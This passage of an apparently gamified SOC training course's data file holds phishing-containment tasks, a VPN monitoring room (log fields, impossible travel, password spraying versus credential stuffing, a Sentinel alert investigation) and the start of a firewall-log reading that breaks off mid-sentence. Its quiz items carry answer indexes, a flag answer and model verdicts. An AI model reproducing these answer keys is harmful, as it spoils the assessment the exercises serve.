            ],
            answer: 2,
            explanation:
              "LatestDeliveryLocation says where each copy sits now. alice.chen, m.okafor and finance-ap@larchpike.example have it in the Inbox, and d.levi has it in the Junk folder, which is still inside the mailbox: users do open junk mail, so that copy is purged too. j.park's copy is in Quarantine, outside the mailbox, so it is not a purge target (it just must not be released). The shared finance-ap mailbox matters most of all: several people read it, and it is exactly where a fake wire request does damage.",
            xp: 20,
          },
          {
            question: "Which account needs endpoint containment right now, and why?",
            options: [
              "alice.chen, because reporting the email means the attachment was opened",
              "m.okafor, because EXCEL.EXE opening the attachment started powershell.exe on fin-ws-014",
              "finance-ap@larchpike.example, because a shared mailbox is the highest-risk recipient",
              "j.park, because the gateway blocked the message for that user",
            ],
            answer: 1,
            explanation:
              "DeviceProcessEvents shows EXCEL.EXE opening Urgent_Wire_Request_Q2.xlsm and starting a hidden, encoded powershell.exe on fin-ws-014 under m.okafor: the macro ran, so that host has an active foothold and is isolated first. Reporting an email is not evidence of opening it, and nothing in the hunt shows alice.chen ran anything. The shared mailbox needs its copy purged, not endpoint isolation. j.park's copy never reached the mailbox.",
            xp: 20,
          },
        ],
      },

      // ── Contain ──
      {
        type: "ordering",
        id: "phishing-ord1",
        heading: "Containment Plan: What Happens First?",
        instructions:
          "You have five containment actions for this campaign. Put them in the priority order this room's containment procedure sets, from first to last.",
        items: [
          { id: "notify", text: "Notify the recipients and thank alice.chen for reporting" },
          { id: "block", text: "Block cfo@globalpartners.example, the relay IP 203.0.113.47 and the attachment hash" },
          { id: "isolate", text: "Isolate fin-ws-014 in EDR, where the macro ran" },
          { id: "creds", text: "Reset m.okafor's password and revoke all of the account's sessions" },
          { id: "purge", text: "Purge the copies in the three Inboxes and the Junk folder" },
        ],
        correct_order: ["isolate", "purge", "block", "creds", "notify"],
        explanation:
          "Stop what is already running, then stop new victims, then stop it coming back. Isolating fin-ws-014 comes first because the payload is executing there and spreads while you work. Purging the four mailbox copies comes next, so nobody else opens the attachment, finance-ap above all. Blocking the sender, relay IP and hash prevents re-delivery. m.okafor's credentials are then reset and the sessions revoked, since a macro that ran under that account may have stolen them. Notification closes the loop with the users. A real team may run some of these in parallel, but this is the priority order when they compete for attention.",
        xp: 30,
      },

      // ── Close the ticket ──
      {
        type: "written_report",
        id: "phishing-wr1",
        heading: "Close the Ticket",
        context:
          "INC-2026-0624-07. The 'URGENT: Wire Transfer Required Before EOD' campaign is contained. The case owner needs your closing summary before the ticket can be closed and the finance team briefed.",
        prompt:
          "Write the closing summary for the ticket: what happened, the evidence (the real indicators from this case), who was affected, what was done, and your verdict.",
        rubricHints: [
          "Say what the email was and what it tried to get the victim to do",
          "Cite the actual indicators you saw: sender and Reply-To addresses, the relay domain and IP, the attachment name",
          "Name who received it, where the copies were, and who opened the attachment on which host",
          "List the containment actions you took, in the order you took them",
          "End with a clear verdict: phishing, spam, BEC or benign",
        ],
        referenceIocs: [
          "cfo@globalpartners.example",
          "gmail-secure-mail.example",
          "mailrelay247.example",
          "203.0.113.47",
          "Urgent_Wire_Request_Q2.xlsm",
          "m.okafor",
          "fin-ws-014",
        ],
        minWords: 80,
        explanation:
          "A strong closing summary reads like this: a BEC phishing email impersonating the CFO of Global Partners (From cfo@globalpartners.example, Reply-To on gmail-secure-mail.example) was relayed through mailrelay247.example from 203.0.113.47 with a macro workbook, Urgent_Wire_Request_Q2.xlsm. DMARC failed for globalpartners.example. Five recipients got it: three copies in Inboxes (including the finance-ap shared mailbox), one in Junk, one quarantined. m.okafor opened the attachment and the macro started PowerShell on fin-ws-014. Actions: host isolated, four mailbox copies purged, sender, IP and hash blocked, m.okafor's password reset and sessions revoked, users notified. Verdict: confirmed phishing (BEC with a malicious attachment). Every value is one you saw in the evidence, so the summary is defensible.",
        xp: 50,
      },
    ],
  },

  // ─────────────────────────────────────────────
  // ROOM 2 — VPN Monitoring
  // ─────────────────────────────────────────────
  {
    id: "vpn-monitoring",
    title: "VPN Monitoring",
    description:
      "Understand what VPN logs reveal about user behavior, detect impossible travel scenarios, identify brute-force authentication patterns, and analyze Cisco AnyConnect and Palo Alto GlobalProtect telemetry.",
    difficulty: "intermediate",
    category: "Log Analysis",
    estimatedMinutes: 35,
    xp: 175,
    icon: "🔒",
    prerequisites: ["networking-protocols", "siem-fundamentals"],
    tasks: [
      // ── Reading 1 ──
      {
        type: "reading",
        id: "vpn-r1",
        heading: "What VPN Logs Actually Tell You",
        content:
          "Think of a VPN (Virtual Private Network) like the secure entrance tunnel to a high-security office building. Employees park their cars in the public car park (the internet), walk through the secure tunnel, and emerge inside the building where all the company resources are. A guard station at the tunnel entrance logs every single person who enters: their name, what badge they used, what time they arrived, how long they stayed, and how many boxes they carried in and out.\n\nVPN logs are that guard station logbook. Every time an employee connects through your corporate VPN, a record is created. For SOC analysts, this data is invaluable because VPN is often the front door that attackers target, and the last layer of perimeter control standing between an attacker and your internal network.\n\n**What fields appear in VPN logs?**\n\n- **Username**: who authenticated (or whose credentials were used)\n- **Source IP / Client IP**: the public internet IP address the connection came from. This reveals the geographic location of the connecting device\n- **VPN Gateway**: which VPN concentrator was used (useful in large organizations with regional gateways)\n- **Authentication Method**: password (checked against LDAP or RADIUS), certificate, or SAML/SSO. With SAML the gateway hands the sign-in to an identity provider such as Entra ID, so the password check and the MFA prompt are recorded in the identity provider's sign-in log, not in the VPN log\n- **Connection Start Time / End Time / Duration**: when did the session begin and end, how long did it last\n- **Bytes In / Bytes Out**: how much data flowed in each direction, on vendors that record it. Cisco AnyConnect writes it when a session ends (ASA message 113019, Bytes xmt and Bytes rcv, counted from the gateway's side). Palo Alto GlobalProtect does not record bytes at all: the volume is in the firewall's TRAFFIC log for the session's internal address. A large volume of data leaving your network through the tunnel can indicate data exfiltration\n- **Tunnel Type**: the transport the tunnel uses, for example IPSec or SSL (GlobalProtect writes IPSec or SSLVPN). Whether the profile is a full tunnel (all traffic goes through the VPN) or a split tunnel (only corporate traffic does, personal browsing bypasses it) is a setting on the gateway, not a field you will find in the session log\n- **Assigned Internal IP**: the IP address the VPN server assigned to the session inside the corporate network\n- **Authentication result**: success or failure, with a reason such as a wrong password or an invalid certificate (an MFA denial is recorded by whoever ran the MFA prompt: the identity provider when SAML is used)\n- **Disconnect Reason**: idle timeout, user disconnected, connection lost, admin terminated\n\n**Split tunneling: the SOC analyst's blind spot**\n\nWhen split tunneling is enabled, traffic to your corporate systems goes through the encrypted VPN tunnel, but everything else (Netflix, personal email, general web browsing) goes directly to the internet, bypassing all corporate security controls: the web proxy, the IDS/IPS, URL filtering, DLP. A user could be connected to VPN and simultaneously downloading malware via their split-tunnel personal traffic, and your network security stack would have zero visibility. That traffic never reaches corporate network controls, but it still happens on the device itself, so evidence of it is found in endpoint telemetry from an EDR (endpoint detection and response) agent, which records file, process and network activity on the laptop wherever it is connected.\n\nThis matters especially for endpoint security: if a remote worker's home machine gets infected, and they connect to VPN, that infected machine is now inside your network perimeter, regardless of whether split tunneling is enabled.\n\n**What normal VPN behavior looks like**\n\nBaseline behavior varies by organization, but healthy patterns typically include:\n- Users connecting from consistent geographic locations (their home country)\n- Connection times matching working hours in the user's time zone\n- Reasonable session durations (hours, not weeks)\n- Bytes out consistent with normal work activity (documents, emails) not massive bulk data transfers\n- Consistent authentication methods (if Alice always uses MFA, a session where only password was used is anomalous)\n- Consistent device (certificate-based VPN can tie sessions to specific enrolled devices)",
        checkpoint: {
          question: "A remote laptop connects with a split-tunnel VPN profile. What visibility does the SOC lose compared with a full tunnel?",
          options: [
            "Corporate-bound traffic leaves the tunnel unencrypted on the home network",
            "Non-corporate traffic skips the corporate proxy, IDS/IPS, URL filter and DLP",
            "The gateway stops logging the session, so start and end times are lost",
            "Personal browsing is added to bytes_out, so transfer volumes are inflated",
          ],
          answer: 1,
          explanation:
            "Split tunneling sends only corporate-bound traffic through the tunnel; everything else goes straight to the internet and never passes the proxy, IDS/IPS, URL filter or DLP. Corporate traffic is still encrypted inside the tunnel, so it is not exposed on the home network. The gateway still logs the session itself: username, times, assigned IP. And personal traffic does not inflate the session's byte counters; it bypasses the gateway, which is exactly why you cannot see it.",
        },
      },

      // ── Question 3 ──
      {
        type: "question",
        id: "vpn-q3",
        question:
          "A remote employee on a split-tunnel VPN session downloaded a malicious file from a public website. Where are you most likely to find evidence of that download?",
        options: [
          "In the corporate web proxy logs, because the user was connected to the VPN",
          "In endpoint telemetry (EDR) on the laptop; the proxy and IDS never saw it",
          "In the VPN gateway logs, which record each URL visited during a session",
          "In the HQ firewall logs, because the VPN client sends all traffic through HQ",
        ],
        answer: 1,
        explanation:
          "With split tunneling, only corporate-bound traffic uses the tunnel; a download from a public site goes straight out of the home connection, so the corporate proxy, IDS/IPS and firewall never see it. What remains is the endpoint itself: EDR file, process and network events on the laptop. Being connected to the VPN does not route personal traffic through the proxy, VPN gateway logs record sessions (and, on some vendors, byte counts) rather than URLs, and sending everything through HQ describes a full tunnel, not a split one.",
        xp: 20,
      },

      // ── Reading 2 ──
      {
        type: "reading",
        id: "vpn-r2",
        heading: "Impossible Travel, Brute Force, and Other VPN Attack Patterns",
        content:
          "Imagine you stamp your passport at customs in New York at 9:00 AM. Then at 9:45 AM the same morning, your passport is stamped in London. That is impossible, you cannot cross the Atlantic Ocean in 45 minutes. If someone is presenting your passport in London while you're still in New York, either your passport has been cloned, or someone stole it.\n\nThis exact logic is the foundation of one of the most powerful security detections in modern SOC work: **impossible travel**.\n\n**Impossible travel detection**\n\nImpossible travel occurs when the same user account authenticates from two locations that are geographically too far apart to be physically possible given the time between logins.\n\nThe calculation: distance between Location A and Location B ÷ time between logins = required travel speed. If required speed > maximum possible travel speed (in practice about 800 km/h: an airliner cruises near 900 km/h, but the time between two logins also covers taxi, climb, descent and the trips to and from the airport, so a real journey averages well below 800 km/h), then it is impossible travel.\n\nFor example:\n- 09:12, user@company.com logs into VPN from Tel Aviv, Israel (IP: 212.143.x.x)\n- 09:41, user@company.com logs into VPN from Moscow, Russia (IP: 95.173.x.x)\n- Distance Tel Aviv → Moscow: approximately 2,760 km\n- Time elapsed: 29 minutes\n- Required speed: 2,760 km ÷ 0.48 hours = 5,750 km/h\n\nThis is physically impossible. The conclusion is one of: the account credentials were stolen and an attacker is using them from a different location; a shared account is being used by two different people simultaneously; or the user is using a VPN/proxy (the apparent location is not their real location).\n\n**VPN authentication brute force**\n\nBrute force against VPN endpoints is extremely common. Attackers use stolen username lists and either known passwords from data breaches (credential stuffing) or systematically try common passwords (password spraying).\n\nThree different credential attacks show up here, and you tell them apart by SHAPE (how the attempts are spread across accounts and passwords) not by how many source addresses are involved:\n- **Password guessing / classic brute force (T1110.001)**: many passwords against **one** account, usually fast and loud. In the logs: repeated auth_failure for the same username, high attempt count.\n- **Password spraying (T1110.003)**: **one** common password (e.g. Summer2024!) tried against **many** accounts, only once or twice each, so no single account ever reaches its lockout threshold. In the logs: many distinct usernames, very low attempt count per account.\n- **Credential stuffing (T1110.004)**: real username+password **pairs** leaked from someone else's breach, replayed against you. Attempts per account are low here too, but the giveaway is the success rate: stuffing produces actual successful logins, because some users reused that password.\n- A burst of failures followed immediately by a success: compromise confirmed, whichever of the three it was.\n\nOne caution about source addresses, because this is exactly where the distinction usually gets mangled: spraying is often described as arriving from many distributed IPs, and it frequently does, but plenty of real sprays come from a single host, and plenty of stuffing runs are spread across a botnet to evade rate limiting. IP spread is useful supporting context, not the thing that defines which attack you are looking at. Classify on the account-and-password shape first.\n\n**Anomalous session behavior post-authentication**\n\nOnce connected, what does the attacker do? Look for:\n- **Abnormally large bytes_out**: exfiltrating data through the VPN tunnel\n- **Connection at unusual hours**: 3:00 AM local time for a finance employee\n- **Connecting from a new country never seen before** for that user\n- **Persistent long-duration sessions**: an attacker might keep a VPN session alive for days\n- **Many rapid successive logins and logouts**: automated probing\n\n**GlobalProtect and AnyConnect specifics**\n\nPalo Alto GlobalProtect has its own log type, GLOBALPROTECT, since PAN-OS 9.1 (older releases wrote these events into the SYSTEM log with subtype globalprotect). Each line carries eventid (portal-auth, gateway-auth, gateway-connected, gateway-logout and others), status (success or failure), srcuser, public_ip, srcregion (a country code), private_ip (the tunnel address, 0.0.0.0 until the tunnel is up), auth_method, tunnel_type (IPSec or SSLVPN), device details (machinename, hostid, serialnumber, client_ver), error on a failure, repeatcnt (identical events within 5 seconds folded into one line, so sum it rather than counting lines), and login_duration in seconds on gateway-logout. It holds no byte counts and no destinations: what the session moved is in the PAN-OS TRAFFIC log for its private_ip. And when the portal authenticates with SAML, GlobalProtect never sees the password or the MFA prompt: wrong passwords, MFA denials and spray patterns are in the identity provider's sign-in log (in Entra ID, errorCode 50126 for a wrong password and 500121 for a failed or denied MFA step).\n\nCisco AnyConnect logs appear in ASA or FTD syslogs (message IDs: **113005** for AAA authentication rejected, **113004** for AAA authentication successful, **113039** when an AnyConnect parent session starts, **722051** for the internal address assigned to the session, and **113019** when the session ends) and include: username, group, client IP, assigned IP and, on 113019, duration, bytes transmitted and received, and the disconnect reason.\n\nBoth vendors export to SIEM via syslog, and modern SIEM platforms correlate VPN authentication events with other log sources (Office 365 sign-ins, EDR, badge access) to detect impossible travel even when an attacker uses a different authentication method on each platform.",
        checkpoint: {
          question: "Which VPN authentication pattern best fits credential stuffing rather than brute force or password spraying?",
          options: [
            "One username failing many times in a row, with a different password each try",
            "Few tries per account, a different password for each, and a few logins succeed",
            "Many usernames each tried once with the same password, and none of them succeed",
            "Failures arriving from hundreds of source IPs instead of from one single host",
          ],
          answer: 1,
          explanation:
            "Stuffing replays real leaked username+password pairs, so each account sees only a few attempts, the password differs per account, and the giveaway is that some logins succeed because users reused passwords. “One username failing many times” is classic brute force. “Same password across many usernames” is password spraying. “Hundreds of source IPs” describes how the traffic is distributed, not which attack it is: the reading warns that IP spread is supporting context, not the defining shape.",
        },
      },

      // ── Question 2 ──
      {
        type: "question",
        id: "vpn-q2",
        question:
          "Your SIEM detects 47 VPN authentication failures from IP 198.51.100.33 targeting 47 different usernames over a 3-minute window, one failure per username. The logs never record the password, but the spraying tool later recovered from that host was configured with a single password, 'Welcome1!'. What attack technique does this describe?",
        options: [
          "Brute force: many passwords tried against one account until one works",
          "Password spraying: one common password tried once across many accounts",
          "Credential stuffing: leaked username and password pairs replayed in bulk",
          "Confirmed compromise: a failure burst that one of the accounts did not survive",
        ],
        answer: 1,
        explanation:
          "One password ('Welcome1!') against 47 accounts, once each, is the spraying shape: no account gets enough failures to lock out. In the logs alone the shape is the tell (one source, many usernames, one failure each), because no authentication log ever records the password tried. Brute force would show many failures against one username. Credential stuffing uses a different, leaked password for each account, not one shared password. And nothing here is a success. Compromise is confirmed only when a failure burst is followed by a successful login, which this log does not show.",
        xp: 20,
      },

      // ── Reading 3 ──
      {
        type: "reading",
        id: "vpn-r3",
        heading: "Building a VPN Monitoring Detection Strategy",
        content:
          "A good security operations center does not just wait for VPN alerts to arrive. It builds a systematic monitoring strategy that defines what 'normal' looks like for each user and then automatically flags deviations. This approach is sometimes called **User and Entity Behavior Analytics (UEBA)**.\n\nThink of it like a bank's fraud detection system for your debit card. The bank knows that you typically spend money in your home city, in amounts under a certain threshold, at certain types of merchants. When a transaction comes in from a foreign country at 3 AM for an unusual amount, the fraud system flags it, not because it has a specific rule that says 'this is fraud', but because it knows your baseline and this deviates significantly.\n\n**Building a VPN baseline per user**\n\nFor each VPN user, you want to establish:\n- **Typical source countries**: Alice always connects from Israel or occasionally from the US when traveling\n- **Typical connection hours**: Bob always connects between 07:00-19:00 UTC+2\n- **Typical session duration**: average 4-6 hours for knowledge workers\n- **Typical bytes transferred**: normal range for their role (developers transfer more than HR staff)\n- **Device fingerprint**: specific certificate or device ID used\n\n**Key VPN detection rules to implement in your SIEM**\n\n1. **Impossible travel**: flag when the same account authenticates from two locations where the implied travel speed exceeds 800 km/h (faster than any real door-to-door journey)\n\n2. **New country first seen**: alert when a user connects from a country they have never connected from before\n\n3. **VPN brute force**: alert on more than 5 authentication failures from the same IP targeting the same account within 10 minutes\n\n4. **Password spraying (multi-account failures)**: alert on more than 20 authentication failures across different accounts from the same IP within 5 minutes. For credential stuffing, key a separate rule on the success rate instead, because replayed leaked pairs produce real successes\n\n5. **Large data transfer post-VPN**: correlate VPN session data with file server and DLP logs; alert if a user downloads unusually large volumes after establishing a VPN connection\n\n6. **VPN success after multiple failures**. Alert when an authentication failure burst is followed by a success (probable compromise)\n\n7. **Non-working-hours connection from foreign country**. Alert when a user connects at 2 AM local time from a country other than their home country\n\n**Responding to a VPN compromise alert**\n\nWhen you suspect an account's VPN credentials have been compromised:\n\nStep 1: Immediately disable the account or terminate the suspicious VPN session\nStep 2: Force a password reset\nStep 3: Review what the attacker accessed during the session: what internal systems, files, and services were reached from the VPN-assigned internal IP\nStep 4: Check other authentication systems (Office 365, cloud console) for signs of the same stolen credentials being used\nStep 5: Check if the legitimate user's device shows any signs of info-stealing malware that may have exfiltrated the VPN credentials\nStep 6: Review the VPN gateway logs for other sessions from the same source IP, the attacker may have targeted other accounts from the same infrastructure\n\n**When MFA passed from a new country**\n\nA login from a new country that completed MFA is ambiguous, not cleared. A one-time code can be relayed in real time by a phishing page, so MFA proves only that a prompt was answered. When nothing confirms the trip and nothing yet proves compromise, do not close the alert on MFA alone and do not declare an attack: escalate to Tier 2, who verify with the user through a verified channel, check physical presence such as badge records, and review what the session reached. The response steps above begin once that check, or other evidence, points to compromise.\n\n**The impossible travel false positive problem**\n\nNot every impossible travel alert represents a compromise. Common benign explanations:\n- **Shared accounts** (service accounts, departmental logins) used by different people in different locations, not a good security practice, but it happens\n- **Legitimate use of personal VPN**: the user's traffic appears to come from a country where their VPN provider has servers, not their actual location\n- **IPv6 geolocation errors**. Geolocation databases are imperfect, especially for IPv6 addresses\n- **Rapid IP reassignment**. ISPs sometimes reassign IP blocks, causing geolocation to show a brief impossible jump\n\nWhen investigating impossible travel, always contact the user (through a verified channel, not email, the email might be compromised) to ask: \"Are you currently traveling? Did you log into the VPN from [Location]?\"",
      },

      // ── Question 1 ──
      {
        type: "question",
        id: "vpn-q1",
        question:
          "A user account shows the following VPN authentication events: 14:22 UTC, successful login from São Paulo, Brazil (IP: 177.84.x.x); 14:55 UTC, successful login from Tokyo, Japan (IP: 203.104.x.x). The distance between São Paulo and Tokyo is approximately 18,000 km. What is the correct assessment?",
        options: [
          "Benign: split tunneling can make one device appear in different countries",
          "Impossible travel: about 32,700 km/h is needed, so suspect stolen credentials",
          "Benign: both logins succeeded, so the user completed authentication each time",
          "Benign: a personal VPN explains the jump, so no follow-up with the user is needed",
        ],
        answer: 1,
        explanation:
          "18,000 km ÷ (33/60) h ≈ 32,700 km/h, far beyond any aircraft, so this is impossible travel and the credentials should be treated as likely compromised until the user confirms otherwise. Split tunneling decides which traffic uses the tunnel; it does not change the public IP the gateway records for the login. A successful login only proves someone had working credentials, not that it was the owner. A personal VPN is a real false-positive cause, but the reading's rule is to verify it with the user through a trusted channel, not to assume it and close the alert.",
        xp: 20,
      },

      // ── Log Analysis ──
      {
        type: "log_analysis",
        id: "vpn-la1",
        heading: "Investigating a Suspicious VPN Login Sequence",
        context:
          "Your SIEM (Microsoft Sentinel) has correlated two Cisco AnyConnect VPN sessions for the same user account within a short time window and raised an impossible-travel alert. The alert below carries both sessions as the analytics rule's custom details (ExtendedProperties), taken from the gateway's session records (ASA 113039 / 722051 / 113019) and joined with the MFA server's authentication log, which records whether a second factor was completed, with the rule's GeoIP lookup for each client address. Examine the timestamps, geolocations, and session details carefully.",
        event: {
          id: "evt-vpn-impossible-001",
          ts: "2026-06-24T06:41:52.000Z",
          source: "vpn",
          vendor: "Microsoft Sentinel",
          event_type: "vpn_login",
          hostname: "vpn-gw-emea.northseawind.example",
          severity: "critical",
          raw: {
            TimeGenerated: "2026-06-24T06:41:52Z",
            AlertName: "Impossible travel: VPN sessions for one user from distant locations",
            AlertSeverity: "High",
            Description: "Two VPN sessions for the same account began from locations too far apart for the time between them.",
            ProviderName: "ASI Scheduled Alerts",
            ProductName: "Azure Sentinel",
            Status: "New",
            StartTime: "2026-06-24T06:12:44Z",
            EndTime: "2026-06-24T06:41:17Z",
            Tactics: "InitialAccess",
            "ExtendedProperties.User": "david.miller@northseawind.example",
            "ExtendedProperties.Gateway": "vpn-gw-emea.northseawind.example",
            "ExtendedProperties.Session1_Start": "2026-06-24T06:12:44Z",
            "ExtendedProperties.Session1_ClientIP": "198.51.100.77",
            "ExtendedProperties.Session1_AssignedIP": "10.200.45.88",
            "ExtendedProperties.Session1_MfaResult": "not performed (connection profile LEGACY-PWD)",
            "ExtendedProperties.Session1_Geo": "Moscow, Russia",
            "ExtendedProperties.Session1_DurationMin": "8",
            "ExtendedProperties.Session1_BytesIn": "48200",
            "ExtendedProperties.Session1_BytesOut": "9842000",
            "ExtendedProperties.Session2_Start": "2026-06-24T06:41:17Z",
            "ExtendedProperties.Session2_ClientIP": "203.0.113.152",
            "ExtendedProperties.Session2_AssignedIP": "10.200.45.91",
            "ExtendedProperties.Session2_MfaResult": "TOTP completed",
            "ExtendedProperties.Session2_Geo": "Tel Aviv, Israel",
            "ExtendedProperties.DistanceKm": "2760",
            "ExtendedProperties.MinutesBetween": "28",
            Entities: "[{\"$id\":\"2\",\"Name\":\"david.miller\",\"UPNSuffix\":\"northseawind.example\",\"Type\":\"account\"},{\"$id\":\"3\",\"Address\":\"198.51.100.77\",\"Type\":\"ip\"},{\"$id\":\"4\",\"Address\":\"203.0.113.152\",\"Type\":\"ip\"}]",
          },
        },
        questions: [
          {
            question:
              "Impossible travel tells you one of the two sessions is probably not david.miller. Which session should you treat as the suspect one, and why?",
            options: [
              "Session 1 (Moscow): it signed in with no second factor; Tel Aviv completed MFA",
              "Session 2 (Tel Aviv): it began later, so it is the login that intruded on the user",
              "Session 2 (Tel Aviv): it is still open, and a session that stays open points to an attacker",
              "Neither: both logins succeeded, so both must have been performed by the account owner",
            ],
            answer: 0,
            explanation:
              "Session 1 signed in with no second factor while Session 2 completed a TOTP code. An attacker holding a stolen password but not the second factor would produce exactly Session 1, and the Tel Aviv session completed the second factor, as the real user would. Which login came second says nothing about which is the intruder: the real user can log in after the attacker. A session that is still open is normal for a user who just started work; the reading's warning is about sessions held open for days. A successful login proves only that someone had working credentials. (Treat the byte counters with care: whether bytes_out means data sent to or from the client depends on the vendor's convention, so confirm that before calling it exfiltration.)",
            xp: 25,
          },
          {
            question:
              "After disabling the account, the response steps say to review the gateway for other accounts targeted from the same attacker infrastructure. Which address do you search for?",
            options: [
              "203.0.113.152",
              "198.51.100.77",
              "10.200.45.88",
              "10.200.45.91",
            ],
            answer: 1,
            explanation:
              "Other targeted accounts would show up as logins from the attacker's public client IP, and the suspect Moscow session came from 198.51.100.77. 203.0.113.152 is the client IP of the Tel Aviv session, which belongs to the real user. 10.200.45.88 and 10.200.45.91 are internal addresses the gateway assigned to the two sessions: they are what you pivot on to see what each session reached inside the network, not where the attacker connects from.",
            xp: 25,
          },
        ],
      },

      // ── Flag ──
      {
        type: "flag",
        id: "vpn-flag1", logTask: "vpn-la1",
        prompt:
          "Back in the 'Investigating a Suspicious VPN Login Sequence' log (david.miller@northseawind.example, not the later j.petrov scenario): to learn which internal systems the attacker reached during the suspect session, you will search internal logs for that session's address inside the network. What is that address?",
        answer: "10.200.45.88",
        hint: "Each session has two addresses: the public one it connected from, and one the gateway handed out for use inside the network. You also need to pick the right session.",
        xp: 35,
      },
      // ── Analyst Choice ──
      {
        type: "analyst_choice" as const,
        id: "vpn-ac1",
        heading: "Verdict: Legitimate Business Travel or Account Takeover?",
        scenario: "09:15 AM Monday. A SIEM alert fires: VPN login for j.petrov@northseawind.example from 203.0.113.209, which the SIEM's GeoIP lookup places in Bangkok, Thailand. The login completed MFA (TOTP). Context the SIEM pulled from other systems: his registered work location is London, his last VPN login was from the United Kingdom on Saturday 20 June at 17:42, and HR has no travel request on file. The user has been with the company 4 years (Engineering), no prior security incidents. Yesterday was Sunday. What is your verdict?",
        event: {
          id: "evt-vpn-ac-001",
          ts: "2026-06-22T09:15:33.000Z",
          source: "vpn" as const,
          vendor: "Cisco AnyConnect",
          event_type: "vpn_login" as const,
          severity: "high" as const,
          hostname: "vpn-gw-apac.northseawind.example",
          user_email: "j.petrov@northseawind.example",
          description: "VPN login from Thailand: user normally connects from London, no travel request filed",
          mitre_technique: "T1078",
          mitre_tactic: "Initial Access",
          raw: {
            timestamp: "Jun 22 2026 09:15:33",
            hostname: "vpn-gw-apac",
            severity: 6,
            message_id: "722051",
            Group: "GP-Engineering",
            User: "j.petrov@northseawind.example",
            IP: "203.0.113.209",
            "IPv4 Address": "10.210.8.44",
            "IPv6 address": "::",
          },
        },
        correct_verdict: "escalate",
        explanation: "Escalation to Tier 2 is the correct action. The evidence is ambiguous: MFA was successfully completed (which means the attacker either has the MFA token, or this IS the real user). Thailand is a common holiday destination. The user has a clean 4-year history. But no travel request was filed and this is a Monday morning login, possibly the first workday of a vacation. Without contacting the user or their manager to confirm travel, you cannot make a TP/FP decision. A Tier-2 analyst should call the user directly, check badge access to the London office, and review what resources were accessed during the VPN session.",
        fp_trap: "MFA was successfully completed: many analysts close this as a benign true positive because 'if the user approved MFA, it must be them'. But the scenario says the second factor was a TOTP code, and a TOTP code can still be stolen: a real-time phishing page can relay the six digits as the user types them, and a stolen TOTP seed generates valid codes on the attacker's device. More importantly, the right process is to verify, not assume. The absence of a travel request is a meaningful gap that requires confirmation.",
        xp: 30,
      },

    ],
  },

  // ─────────────────────────────────────────────
  // ROOM 3 — Firewall Log Analysis
  // ─────────────────────────────────────────────
  {
    id: "firewall-log-analysis",
    title: "Firewall Log Analysis",
    description:
      "Master the art of reading firewall logs. Identify port scans, C2 beacon patterns, and blocked outbound threats across FortiGate, Palo Alto, and Check Point NGFW telemetry.",
    difficulty: "intermediate",
    category: "Log Analysis",
    estimatedMinutes: 40,
    xp: 175,
    icon: "🧱",
    prerequisites: ["firewall-network-security", "siem-fundamentals"],
    tasks: [
      // ── Reading 1 ──
      {
        type: "reading",
        id: "fw-r1",
        heading: "Understanding Firewall Logs: The Security Guard's Logbook",
        content:
          "Imagine the firewall as the security guard at the entrance to a very large office building. Every person (packet) that wants to enter or leave must pass the guard's desk. The guard checks ID (source IP), checks the destination (destination IP and port), and compares them against a rulebook. If the rulebook says 'allow', the person is let through; if it says 'deny' or 'drop', they are turned away or quietly ignored. The guard writes down every single interaction in a logbook.\n\nFirewall logs are that logbook. And for a SOC analyst, it is one of the richest sources of network visibility you have.\n\n**Core firewall log fields**\n\nEvery firewall, regardless of vendor, captures some version of these fields:\n\n- **srcip (source IP)**: where the traffic originates. For outbound traffic, this is the internal machine's IP. For inbound, this is the internet IP attacking you.\n- **dstip (destination IP)**: where the traffic is going. For outbound, this is the internet server being contacted. For inbound, this is your server being targeted.\n- **srcport**: the source port (an ephemeral port for outbound connections: 49152-65535 on modern Windows; Linux defaults to 32768-60999)\n- **dstport / service**: the destination port. Port 80 = HTTP, 443 = HTTPS, 22 = SSH, 3389 = RDP, 3306 = MySQL. The port tells you what service or protocol is involved.\n- **proto / protocol**: TCP, UDP, or ICMP\n- **action**: allow, deny, drop, reject, reset. **Allow** = traffic was permitted. **Drop** = traffic was silently discarded (no response, useful against scanners). **Reject / Reset** = traffic was stopped and the sender was told so (a TCP reset or an ICMP unreachable). **Deny/Block** means different things per vendor: FortiGate's 'deny' drops silently by default, while Check Point uses 'Drop' for silent and 'Reject' for answered, always check which one your vendor means.\n- **bytes sent / bytes received**: payload size. Large bytes_sent in a normally-small-traffic session can indicate data exfiltration. Consistent tiny payloads at regular intervals can indicate C2 beaconing.\n- **duration**: how long the session lasted\n- **rule_name / rule_uid**: which specific firewall rule was triggered. Rule hit counts in dashboards show which rules are most active.\n- **policy_name**: the policy set that the rule belongs to\n\n**Stateful vs stateless inspection**\n\nA **stateless** firewall checks each packet individually against rules. It is fast but can be fooled by packet fragmentation and does not understand context.\n\nA **stateful** firewall tracks the **state** of network connections. It knows whether a packet is part of an established connection or a new one. For example: if your internal machine initiates a TCP connection to a web server, the firewall allows the response packets back in automatically because it knows those are part of an established session. This prevents attacks that try to inject malicious traffic disguised as return traffic.\n\nAll modern enterprise firewalls (FortiGate, Palo Alto, Check Point, Cisco FTD) are stateful. In fact, they are Next-Generation Firewalls (NGFW) that also do deep packet inspection, SSL decryption, application identification, and IPS/IDS integration.\n\n**Reading FortiGate logs**\n\nFortiGate uses a key-value format in syslogs. Important fields:\n- `logid`: a numeric log identifier (e.g., 0000000013 = traffic forward)\n- `type=traffic` and `subtype=forward`: standard traffic log\n- `action`: accept or deny when a session is allowed or blocked, then close, timeout, client-rst or server-rst for how an allowed session ended (start, dns and ip-conn also exist). There is no `drop` in FortiGate traffic logs: a policy block is `deny`, and only the IPS log writes `dropped`\n- `vd`: virtual domain (VDOM) the traffic passed through\n- `sentbyte` / `rcvdbyte`: bytes sent by source / received from destination\n- `srccountry` / `dstcountry`: geographic lookup of source/destination IPs\n- `policyid`: which policy number matched (maps to rule_name in the policy table)\n\n**Reading Palo Alto PAN-OS logs**\n\nPAN-OS uses CSV or syslog format with a defined field order:\n- `TRAFFIC` log type\n- `rule`: the rule name that matched\n- `from`/`to`: security zones (e.g., Trust → Untrust)\n- `app`: application identified by App-ID (e.g., ssl, web-browsing, bittorrent)\n- `bytes_sent`/`bytes_received`\n- `session_end_reason`: tcp-fin, aged-out, policy-deny, threat\n\n**Reading Check Point logs**\n\nCheck Point gateways send their logs to a SIEM through Log Exporter, as `key:\"value\"` pairs:\n- `rule_name`: the matched rule\n- `inzone`/`outzone`: traffic direction\n- `product`: which blade generated the log (`VPN-1 & FireWall-1` for the firewall, `URL Filtering`, `Application Control`, `SmartDefense` for IPS). A CEF export moves it: the blade name sits in the CEF header's product 